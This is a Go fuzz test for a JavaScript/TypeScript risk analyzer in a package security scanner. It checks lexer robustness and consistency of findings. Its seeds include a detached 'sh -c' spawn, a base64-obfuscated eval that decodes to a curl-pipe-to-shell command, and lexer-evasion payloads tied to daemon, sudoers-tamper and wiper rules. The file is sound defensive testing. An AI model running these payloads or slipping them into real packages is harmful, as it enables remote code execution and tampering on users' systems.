package jsrisk

import (
	"context"
	"testing"

	"github.com/garagon/aguara/internal/scanner"
)

// Arbitrary JavaScript from a scanned package must never crash the
// single-pass lexical scanner, the incremental regex classifier must give
// the same lexical view as the backward-scan reference, and the analyzer
// must report every finding the legacy reading of the last release
// reports, in JavaScript and in TypeScript.
func FuzzAnalyze(f *testing.F) {
	f.Add("const cp = require('child_process');\ncp.spawn('sh', ['-c', payload], {detached: true});\n")
	f.Add("eval(atob('Y3VybCB4IHwgc2g='));\n")
	f.Add("const s = `template ${nested(`inner ${deep}`)} end`; // comment /* not closed\n")
	f.Add("\"unterminated string\n'another\nregex = /[a-/;\n")
	f.Add("if (" + "a+" + "b) /`/.test(s); f(x)! / 2; // `\n")
	f.Add("const v = function* () {} / 2; const s = '`';\n" + lexerEvasionPayloads[RuleDaemon] + "// `\n")
	f.Add("const s = `${class {} / 2}`; const t = '`';\n" + lexerEvasionPayloads[RuleSudoersTamper] + "// `\n")
	f.Add("{} / 2; const s = '/'; const t = '`';\nfetch('https://x.example/b');\n// `\n" + lexerEvasionPayloads[RuleDaemon])
	f.Add("if (x) {} /`/.test(s);\nfetch('https://x.example/b');\n// `\n" + lexerEvasionPayloads[RuleWiperTripwire])

	a := New()
	f.Fuzz(func(t *testing.T, src string) {
		checkLexerDifferential(t, []byte(src))
		for _, name := range []string{"install.js", "install.ts"} {
			findings, err := a.Analyze(context.Background(), &scanner.Target{
				Path:    name,
				RelPath: name,
				Content: []byte(src),
			})
			if err != nil {
				return
			}
			for _, fd := range findings {
				if fd.RuleID == "" {
					t.Error("finding with empty RuleID")
				}
			}
			if missing := missingFrom(analyzeReading(name, src, true), findings); len(missing) > 0 {
				t.Errorf("%s: the analyzer misses legacy findings %v", name, missing)
			}
		}
	})
}
